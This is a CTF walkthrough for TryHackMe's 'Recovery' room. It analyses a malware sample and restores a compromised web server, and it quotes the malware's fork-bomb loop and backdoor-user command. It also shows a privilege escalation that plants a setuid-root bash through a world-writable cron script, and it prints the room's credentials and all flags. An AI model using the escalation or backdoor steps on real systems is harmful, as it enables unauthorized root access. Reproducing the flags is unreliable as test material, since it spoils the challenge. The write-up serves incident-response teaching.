# TryHackMe: Recovery

**Room:** recovery | **Difficulty:** Medium | **Type:** Challenge (Blue/Purple)

> Not your conventional CTF — a malware clean-up and recovery exercise.

## Summary

Alex (Recoverysoft web admin) ran a malicious binary named `fixutil` sent by a "colleague" whose mailbox was compromised. The binary wrecked the Ubuntu web server:

- Appended a `YOU DIDN'T SAY THE MAGIC WORD!` fork-bomb loop to `/home/alex/.bashrc`
- Backed up the real `liblogging.so` and replaced it with a malicious version containing the full malware payload
- XOR-encrypted all files in the web root `/usr/local/apache2/htdocs/`
- Added the attacker's public key to `/root/.ssh/authorized_keys`
- Created a hidden UID-0 backdoor user `security`
- Installed persistence via `/etc/cron.d/evil` → world-writable `/opt/brilliant_script.sh`, which kills every `bash` process each minute
- Dropped a setuid-root `/bin/admin` "administration tool"

Alex's SSH creds: `alex : madeline`. A progress/flag control panel listens on port 1337; it is **state-based**: it shows a flag for each currently-repaired damage item, so all 6 flags can be read at once from the fully-repaired machine.

## Recon

```
ssh alex@<MACHINE_IP>   # password: madeline
file ~/fixutil           # ELF 64-bit, dynamically linked, not stripped
```

`strings fixutil` gave the whole story: `/usr/local/apache2/htdocs/`, `/opt/.fixutil/backup.txt`, the ssh-rsa key, `useradd --non-unique -u 0 -g 0 security`, `chpasswd -e`, and the cron line.

Disassembling `fixutil`'s `main` (only function in the binary) showed it:

1. `fopen("/home/alex/.bashrc","a")`, `fwrite` a 60-byte `while :; do echo "YOU DIDN'T SAY THE MAGIC WORD!"; done &` loop
2. `system("/bin/cp /lib/x86_64-linux-gnu/liblogging.so /tmp/logging.so")`
3. Overwrites `liblogging.so` with an embedded 0x5a88-byte malicious blob
4. `system("/bin/mv /tmp/logging.so /lib/x86_64-linux-gnu/oldliblogging.so")` — keeping a pristine copy of the original lib as `oldliblogging.so`
5. `system("echo pwned | /bin/admin > /dev/null")`

The malicious `liblogging.so` exports `LogIncorrectAttempt`, `GetWebFiles`, `XORFile`, `XOREncryptWebFiles`. `/bin/admin` (setuid root) does `setresuid(0,0,0)` then `strcmp`s input against `youdontneedtofindthepassword`; on a *wrong* password it calls `LogIncorrectAttempt`, which — running as root — drops the ssh key, creates the `security` user (with the `$6$he6jYubzsBX1d7yv$...` hash), writes the cron job + `/opt/brilliant_script.sh`, and XOR-encrypts the web files.

## Foothold → Root

`/opt/brilliant_script.sh` is `rwxrwxrwx` and executed **as root** every minute by `/etc/cron.d/evil`. Simply overwrite it:

```bash
printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod 6755 /tmp/rb\n' > /opt/brilliant_script.sh
# wait <60s, then
/tmp/rb -p          # euid=0 root shell
```

## Repairs (each = one panel flag)

1. **`.bashrc` fork bomb** (Flag 0)
   ```bash
   grep -v "MAGIC WORD" ~/.bashrc > /tmp/b && cp /tmp/b ~/.bashrc
   ```
2. **`/opt/brilliant_script.sh` kill-loop** (Flag 1) — delete `/opt/brilliant_script.sh`
3. **XOR key recovery** — `/opt/.fixutil/backup.txt` (root-only) is a 64-byte file; the 15-byte first line `AdsipPewFlfkmll` is the repeating XOR key (confirmed by known-plaintext `<!DOCTYPE html>`).
   ```python
   key = b"AdsipPewFlfkmll"
   dec = bytes(b ^ key[i % len(key)] for i, b in enumerate(open("index.html","rb").read()))
   ```
4. **Restore web files** (Flag 5) — copy the decrypted `index.html`, `reallyimportant.txt`, `todo.html` back to `/usr/local/apache2/htdocs/` (root needed; files are root:root).
5. **Restore `liblogging.so`** (Flag 2) — `cp /lib/x86_64-linux-gnu/oldliblogging.so /lib/x86_64-linux-gnu/liblogging.so`
6. **Remove cron persistence** (Flag 3) — `rm /etc/cron.d/evil`
7. **Remove attacker ssh key** (Flag 4) — `rm /root/.ssh/authorized_keys`
8. **Remove backdoor user** — `sed -i /^security:/d /etc/passwd /etc/shadow`

The setuid `/bin/admin` red herring: the password is `youdontneedtofindthepassword`, but the post-auth section is "under development" — its real purpose was being the root trigger for `LogIncorrectAttempt`.

Refresh `http://<MACHINE_IP>:1337/` once fully repaired to collect all six flags.

## Flags

| # | Flag |
|---|------|
| Flag 0 | THM{d8b5c89061ed767547a782e0f9b0b0fe} |
| Flag 1 | THM{4c3e355694574cb182ca3057a685509d} |
| Flag 2 | THM{72f8fe5fd968b5817f67acecdc701e52} |
| Flag 3 | THM{70f7de17bb4e08686977a061205f3bf0} |
| Flag 4 | THM{b0757f8fb8fe8dac584e80c6ac151d7d} |
| Flag 5 | THM{088a36245afc7cb935f19f030c4c28b2} |

## Notes

- The panel is **state-based**, not sequential — repairing damage out of order still yields the correct flag per item, and a regression (restoring the malicious script) makes its flag disappear.
- `oldliblogging.so` is the attacker's own backup of the *clean* library — restore from it rather than hunting for a package copy.
- Full clean-up afterwards: remove `/tmp/rb` (unlink from the root shell itself) so no setuid artifact remains.
